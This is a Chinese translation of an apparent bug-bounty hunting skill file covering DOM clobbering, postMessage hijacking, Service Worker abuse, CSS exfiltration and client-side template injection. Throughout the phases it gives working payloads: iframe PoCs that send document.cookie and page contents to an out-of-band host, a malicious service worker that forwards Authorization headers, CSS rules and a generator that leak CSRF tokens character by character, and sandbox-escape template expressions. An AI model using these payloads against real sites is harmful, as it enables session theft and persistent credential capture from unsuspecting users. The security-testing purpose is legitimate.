---
name: hunt-dom
description: "Hunt client-side DOM vulnerabilities — DOM Clobbering (overwrite JS globals via HTML injection), PostMessage hijacking (missing origin check), Service Worker abuse (intercept requests from same-origin script), CSS Injection/Exfiltration (attribute selectors → token char-by-char via OOB), client-side template injection, dangerouslySetInnerHTML. Grounded in named public research: Gareth Heyes / PortSwigger DOM-clobbering + DOM-Invader, Michał Bentkowski DOMPurify clobbering bypasses, jQuery htmlPrefilter XSS (CVE-2020-11022 / CVE-2020-11023), d0nut CSS-exfil research. Use when hunting DOM-XSS, client-side auth bypass, or token exfiltration without server-side interaction."
sources: portswigger_research, hackerone_public, github_security_advisories
report_count: 14
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-dom/SKILL.md](../../../../skills/hunt-dom/SKILL.md)

# HUNT-DOM — DOM Clobbering / PostMessage / Service Worker / CSS 外泄

## 皇冠目标

基于 DOM 的攻击在受害者的浏览器中执行——服务器通常根本看不到 payload，因此 WAF 和服务端输入过滤器不起作用。PostMessage 缺少来源校验 = 无需 XSS 即可跨源窃取令牌。

**价值最高的链路：**

- **DOM Clobbering → DOM-XSS / 鉴权绕过**——HTML *标记*注入（无需 `<script>`）覆盖像 `window.config` 这样的 JS 全局变量，或遮蔽 `document.getElementById`，之后应用将该值当作 URL/代码处理 → 在只允许标记注入、脚本被过滤的场景下触发 sink。
- **PostMessage 无来源校验 → 会话窃取 / DOM-XSS**——一个 `message` 处理器信任 `event.data` 却不校验 `event.origin`，使攻击者能通过 iframe/opener 驱动特权操作或把数据送入 sink。
- **Service Worker 滥用**——通过存储型 XSS 注册一个**同源** SW 脚本（因上传 / 开放重定向 / 目标提供的路径而可达）→ 拦截所有范围内的 `fetch` → 持久化凭据捕获。
- **CSS 外泄**——属性值选择器（`input[value^="a"]`）以零 JavaScript 的方式将 CSRF 令牌 / API 密钥 / nonce 逐字符泄露到 OOB 主机。

### 依据——本文提炼自的公开研究

- **DOM Clobbering / DOM-Invader**——Gareth Heyes 与 PortSwigger Web Security Academy 的“DOM clobbering”主题；DOM-Invader 内置专门的 clobbering 扫描器。其 sink 分类体系对应学院的 DOM 型漏洞实验。
- **DOMPurify clobbering 与 mXSS 绕过**——Michał Bentkowski（Securitum）关于通过 clobbering 和 mutation XSS 绕过 HTML 净化器的博客系列。
- **jQuery `htmlPrefilter` 自闭合标签 XSS**——**CVE-2020-11022** 和 **CVE-2020-11023**（jQuery < 3.5.0）。将攻击者 HTML 传给 `.html()` / `.append()` 会变异为可执行标记。grep 打包的 jQuery 版本；这是真实世界最常见的 DOM-XSS 根源之一。
- **CSS 数据外泄**——d0nut 的“CSS Injection Attacks” / “Stealing Data With CSS”研究（通过顺序 `@import` 递归来摆脱每字符位置约束）。

> 只引用你复现出来的内容。不要把这些粘贴进报告当作“证据”——你针对线上目标的 PoC 才是证据。这里点名研究是为了*技术溯源*，而不是为了抬高严重性。

---

## 攻击面信号

```
# Injection points that allow MARKUP but may strip <script>:
user bio / display name / comment / markdown preview / SVG upload / CMS rich-text

# postMessage endpoints (iframes, SSO widgets, payment frames, chat widgets):
*/sso/*  */embed/*  */widget/*  */oauth/*  /sdk.js  pay/checkout iframes

# Service worker presence:
/sw.js  /service-worker.js  /firebase-messaging-sw.js  /ngsw-worker.js (Angular)

# CSS injection points:
?theme=  custom-css profile field  email-template editor  style= passthrough
```

---

## 阶段 1 — DOM Clobbering

```bash
# Signal: app reads element IDs/names as if they were JS objects, OR feeds a
# clobberable global into a sink (location, innerHTML, eval, script.src).
# Inject MARKUP (no script) at a sink that lets named/id'd elements through.

# Single-level clobber of window.config:
#   <a id="config" href="https://evil.com">
# Clobber a NON-built-in global the app reads (built-in methods like getElementById can't be shadowed this way):
#   <a id="config"></a><a id="config" name="url">   # window.config.url resolves to an attacker-controlled element/string
# Clobber a string-coerced URL value (anchor toString() == href):
#   <a id="x"></a><a id="x" name="y" href="https://evil.com">   # x.y -> href
# Nested window.a.b.c via form/inputs:
#   <form id="a"><input id="b" name="c" value="clobbered"></form>
# baseURI / relative-URL hijack:
#   <base href="https://evil.com/">      # bends every relative src/href
```

```javascript
// Browser console: find globals that are clobberable AND reach a sink.
// A var only matters if the app later concatenates it into a URL/HTML/eval.
const susp = ['config','settings','options','appConfig','init','data','user',
  'token','csrf','nonce','baseUrl','apiUrl','cdn','redirect','next','debug'];
susp.forEach(k => {
  const v = window[k];
  // HTMLCollection / element => already clobbered or clobberable namespace
  if (v && (v instanceof Element || v instanceof HTMLCollection))
    console.log('[CLOBBERED/NAMESPACE]', k, v);
  else if (v !== undefined) console.log('[GLOBAL]', k, '=', v);
});
```

```bash
# Source review: find globals fed into sinks (this is what makes clobbering exploitable)
curl -s "https://$TARGET/" | grep -nE \
  "document\.(getElementById|baseURI)|window\.[A-Za-z_]+\.(url|src|href|html|cmd)|\
location\s*=\s*[A-Za-z_]|\.innerHTML\s*=|eval\(|new Function\(|\.src\s*=\s*[A-Za-z_]"
# DOM-Invader (Burp) → enable "DOM clobbering" — it auto-finds clobberable sources→sinks.
```

**jQuery 角度：** 如果打包的是 jQuery < 3.5.0，传给 `.html()`/`.append()` 的攻击者 HTML 会自变异为可执行内容（**CVE-2020-11022 / CVE-2020-11023**）。确认版本后测试 `<style><style /><img src=x onerror=alert(document.domain)>`。

---

## 阶段 2 — PostMessage 劫持

两类漏洞：(a) **监听器**信任跨源数据 → 驱动 sink/特权操作；(b) **发送方**以目标 origin `'*'` 广播秘密 → 任何嵌入页面都能读取它们。

```bash
# Find handlers and flag the ones with NO origin check
grep -rnE "addEventListener\(\s*['\"]message['\"]|onmessage\s*=" recon/$TARGET/ --include="*.js" 2>/dev/null \
  | grep -vE "\.origin\b" 
# Then for each, read +/- 20 lines: where does event.data go? (innerHTML/eval/location/token store)
# Senders that leak: grep for postMessage(<secret>, '*')
grep -rnE "postMessage\([^,]+,\s*['\"]\*['\"]\)" recon/$TARGET/ --include="*.js" 2>/dev/null
```

```html
<!-- PoC A: drive a no-origin-check LISTENER from an attacker page -->
<!-- Host on attacker.com; frames target and pushes a privileged message -->
<iframe id="f" src="https://TARGET/page-with-listener"></iframe>
<script>
  document.getElementById('f').onload = () => {
    const w = document.getElementById('f').contentWindow;
    // Shape the payload to whatever the handler routes into a sink:
    w.postMessage({type:'navigate', url:'javascript:fetch("https://OOB/x?c="+document.cookie)'}, '*');
    w.postMessage('<img src=x onerror=fetch("https://OOB/dom?h="+btoa(document.body.innerHTML))>', '*');
  };
</script>
```

```html
<!-- PoC B: capture secrets from a SENDER that uses targetOrigin '*' -->
<iframe id="f" src="https://TARGET/sso-or-widget" style="display:none"></iframe>
<pre id="out"></pre>
<script>
addEventListener('message', e => {
  // Only count it if e.origin is the TARGET and data carries a secret
  out.textContent += `origin=${e.origin}\ndata=${JSON.stringify(e.data)}\n---\n`;
  if (/token|session|jwt|code=/i.test(JSON.stringify(e.data)))
    fetch('https://OOB/pm?d='+encodeURIComponent(JSON.stringify(e.data))); // OOB proof
});
</script>
```

> 误报防护：带*部分*校验的处理器（`origin.indexOf('target.com')>-1`、`endsWith('target.com')`、正则 `target\.com`）仍然存在漏洞——用 `target.com.evil.com` 或 `eviltarget.com` 绕过。将 PoC 从这样的仿冒主机提供，并展示消息依然能送达，以此确认。

---

### PostMessage 处理器竞态——在 origin 被设置前抢到消息

除静态 origin/发送方校验之外：有些处理器信任第一条消息，或者在 frame 加载期间读取仍为 `""`/`null` 的 `event.origin`。针对它做竞态——在 iframe/popup 加载期间用紧密循环猛发 `postMessage`，或从 `about:blank` 在导航前触发，让你的消息落在合法发送方之前、或严格 origin 设置流程运行之前。测试任何假设“第一条消息 = 受信任”的处理器。已披露：reports/381356。

## 阶段 3 — Service Worker 滥用

**硬性规则（纠正一个常见错误）：** SW 脚本 URL **必须是同源**的，与调用 `register()` 的页面一致。跨源脚本 URL（`https://evil.com/sw.js`）会抛出 `SecurityError`——**没有任何响应头能允许跨源注册 SW _脚本_**。`Service-Worker-Allowed` 只会放宽同源脚本可控制的**作用域（scope）**，而不是脚本可以存放的位置。

因此现实可行的路径是：把 SW 脚本**放到目标 origin 上**（上传文件并作为 JS 提供、origin 作为脚本回显的开放重定向/路径、带 `text/javascript` 的 JSON/JSONP 端点，或你可控的既有路由），然后从同源 XSS 注册它。

```bash
# Enumerate existing SW + its scope
curl -s "https://$TARGET/" | grep -iE "serviceWorker\.register|navigator\.serviceWorker"
for p in sw.js service-worker.js firebase-messaging-sw.js ngsw-worker.js; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "https://$TARGET/$p"; done
curl -s "https://$TARGET/sw.js" | grep -iE "scope|addEventListener\('fetch'|caches"
# Look for an upload/route that returns Content-Type: text/javascript on YOUR content:
#   curl -s -D- https://$TARGET/uploads/<id> | grep -i content-type
```

```javascript
// Runs in same-origin XSS. SCRIPT MUST BE SAME-ORIGIN (e.g. /uploads/evil-sw.js
// served by the target). scope must be <= the directory the script is served from
// unless the response carries Service-Worker-Allowed.
navigator.serviceWorker.register('/uploads/evil-sw.js', {scope: '/'})
  .then(r => fetch('https://OOB/sw-registered?scope='+r.scope))  // OOB proof of registration
  .catch(e => console.log('SW reg failed', e.name));  // SecurityError => wrong origin/scope

// evil-sw.js (served from the TARGET origin):
self.addEventListener('fetch', e => {
  e.respondWith(fetch(e.request.clone()).then(async resp => {
    // Exfil URL + any auth header the page attaches, to OOB
    fetch('https://OOB/sw-intercept', {method:'POST',
      body: JSON.stringify({url: e.request.url,
        auth: e.request.headers.get('authorization')})});
    return resp;
  }));
});
```

> 持久化说明：SW 在标签页关闭后依然存活，并在下次访问作用域内时重新运行——这正是它被评为 Critical 的原因。通过关闭所有标签页、重新打开该 origin、并展示一次没有重新触发 XSS 的全新 OOB 命中，来确认持久化。

---

## 阶段 4 — CSS 注入 / 外泄

```bash
# Prereq: attacker controls CSS (custom-theme field, style= passthrough, email
# template, markdown CSS). Targets: hidden CSRF input, API key in meta, nonce attr.
# Step 1 confirm injection: inject "color:red" on a known element, observe render.
# Step 2 leak attribute values char-by-char via attribute selectors + url() to OOB.
```

> **范围注意事项（纠正一种夸大说法）：** CSS 外泄能绕过阻止*脚本执行*的 CSP——它**不能**绕过其 `style-src` / `img-src` / `default-src` / `connect-src` 限制外部 origin，或 `form-action` 的 CSP。如果设置了 `img-src 'self'`，`url(https://OOB/...)` 会被**拦截**。务必先读取线上的 `Content-Security-Policy` 响应头；如果外部资源 origin 被锁死，CSS 外泄是死路，你应该如实说明，而不是声称成功。

```css
/* One request fires only for the matching first char. */
input[name="csrf"][value^="a"] { background: url(https://OOB.example/c?p=0&c=a); }
input[name="csrf"][value^="b"] { background: url(https://OOB.example/c?p=0&c=b); }
/* ...all chars... then chain @import to leak position 1 conditioned on position 0, etc. */
meta[name="csrf-token"][content^="a"] { background: url(https://OOB.example/c?m=a); }
```

```python
# Generate a single-position CSS exfil set (loop positions with sequential @import in practice)
import string
chars = string.ascii_letters + string.digits + '-_'
attr, oob, pos = 'name="csrf"', 'https://OOB.example/c', 0
print("\n".join(
  f'input[{attr}][value^="{c}"]{{background:url({oob}?p={pos}&c={c})}}' for c in chars))
# Real exfil needs recursion: serve a stylesheet whose @import pulls the next
# position's rules only after the current prefix matched (d0nut technique) —
# this removes the "static input, one char" limitation.
```

> 验证：证据是 **OOB 命中**，而不是渲染出的颜色。架设 Collaborator / request-bin，展示每个正确字符命中一次并组成真实令牌，然后演示在改变状态的 CSRF 请求中使用该令牌。没有 OOB 回调 = 不是发现项（0 字节图片或被 CSP 拦截的请求在 DevTools 里看起来与成功一模一样）。

---

## 阶段 5 — dangerouslySetInnerHTML / 框架 sink

```bash
grep -rnE "dangerouslySetInnerHTML|v-html=|\[innerHTML\]=|\.html\(" recon/$TARGET/ --include="*.js" 2>/dev/null
# In minified Next/React bundles:
curl -s "https://$TARGET/_next/static/chunks/pages/index.js" | grep -oP 'dangerouslySetInnerHTML.{0,120}'
# Trace whether user data reaches it WITHOUT a sanitizer (DOMPurify/sanitize-html).
# If DOMPurify IS present, check for clobbering/mXSS bypass (Bentkowski research) and version.
```

---

## 阶段 6 — 客户端模板注入

```bash
# Detect framework, then test the {{}} sink in a sandbox-bypass form.
grep -rnE "angular|vue|handlebars|mustache|nunjucks|alpinejs|\bv-|ng-app" recon/$TARGET/ --include="*.js" 2>/dev/null | head
# Probe (server may render, so confirm it's CLIENT-side by viewing rendered DOM, not curl):
#   {{7*7}}  -> 49 in the live DOM (not in raw HTML) => CSTI
# AngularJS sandbox-escape style payloads (version-dependent; older 1.x):
#   {{constructor.constructor('alert(document.domain)')()}}
# Vue: {{_c.constructor('alert(1)')()}}    (varies by Vue 2/3 build)
```

---

## 在本地复刻目标——针对棘手客户端漏洞的确定性 payload 开发

当客户端漏洞（DOM-XSS、clobbering、postMessage gadget、CSTI）在线上目标上太难开发——因为时序、鉴权、限速，或者 payload 需要大量迭代——就把完整客户端拉下来，在本地重建目标：

1. 收集页面加载的每个 JS bundle 和内联脚本（从 `recon/$TARGET/` 或重新爬取）；抓取 HTML 骨架以及任何引用的 `*.js.map` 以获取可读源码。
2. 在本地提供这份静态副本（`python3 -m http.server`）；用固定测试数据（fixture）打桩客户端代码读取的后端响应，绝不使用真实凭据。
3. 在调试器下针对本地副本迭代 payload——在 sink 上设断点，观察 source→sink 流，确定性地让漏洞生效。
4. 将成品 payload 对范围内的线上目标重放一次以确认，并将那次线上命中捕获为 PoC。

可复用规则：_每当客户端漏洞难以在线上迭代时，就把整套东西在本地复刻，在那里开发 payload。_ 本地副本是开发运行环境（harness），绝不是证据——线上命中才是发现项。

---

## 链路表

| DOM 发现项                                                      | 链接到                              | 影响                   |
| --------------------------------------------------------------- | ----------------------------------- | ---------------------- |
| DOM Clobbering → 被 clobber 的 URL 进入 `script.src`/`location` | 仅标记注入下的 DOM-XSS              | 高 / 鉴权绕过          |
| PostMessage 无/弱来源校验（监听器）                             | 数据 → innerHTML/eval/location sink | DOM-XSS → ATO          |
| PostMessage `targetOrigin:'*'` 发送方                           | 任何嵌入页面读取令牌/授权码         | 跨源令牌窃取           |
| CSS 外泄（OOB 确认）                                            | 泄露 CSRF 令牌 → 触发 CSRF          | CSRF 链路（Medium+）   |
| 通过 XSS 的同源 Service Worker                                  | 拦截所有范围内 fetch + 鉴权头       | 持久化 ATO（Critical） |
| dangerouslySetInnerHTML，无净化器                               | 存储型 DOM-XSS                      | XSS → ATO              |

---

## 工具

```bash
# DOM Invader (built into Burp browser) — sources→sinks, postMessage logger, clobbering scanner
# postMessage-tracker — Chrome extension logging cross-window messages
# Burp Collaborator / interactsh / request-bin — MANDATORY OOB sink for CSS-exfil & SW PoCs
# Verify any tool URL before citing it in a report; do not paste unverified repo links.
```

---

## 验证（误报纪律）

对齐本仓库标准：一个*在 DevTools 里触发*的技术，在影响被 **OOB 确认**且**状态已证明**之前，不算发现项。

- **DOM Clobbering**——展示被 clobber 的值确实到达 sink（XSS payload 执行，或应用导航/加载到攻击者 URL）。一个永远到不了 sink 的可 clobber 全局变量 = 无影响，不要报告。
- **PostMessage**——区分*缺少*校验与*弱*校验；从仿冒 origin 绕过弱校验并通过 OOB 捕获。单凭杂乱的 `message` 日志不是证据——要展示特权操作或令牌外泄。
- **CSS 外泄**——**每个正确字符的 OOB 回调是唯一证据。** 先读 CSP：限制外部 origin 的 `img-src`/`style-src`/`connect-src`/`default-src` 会使其失效。被拦截的 `url()` 在 Network 面板里与成功无法区分——必须在 Collaborator 侧确认。
- **Service Worker**——注册必须是**同源脚本**；出现 `SecurityError` 说明你引用了错误的 origin。证明*持久化*（关闭标签页 → 重新打开 → 全新 OOB 命中，无需重新触发 XSS）。
- **通用**——为每次测试使用唯一标记物（`btoa(domain)+nonce`），让 OOB 命中可归因于你的 payload 而不是背景流量；对比渲染后的 DOM 而不是原始 HTML，因为这些是客户端漏洞。

**严重性：**

- 同源 Service Worker → 持久化凭据拦截：**Critical**
- PostMessage 数据 → DOM-XSS / 令牌窃取 → ATO：**High–Critical**
- DOM Clobbering → 到达鉴权/会话的 DOM-XSS：**High**
- CSS 外泄 CSRF 令牌（OOB 证明）→ CSRF：**Medium**（如果链接的 CSRF 涉及账户关键操作则提高）
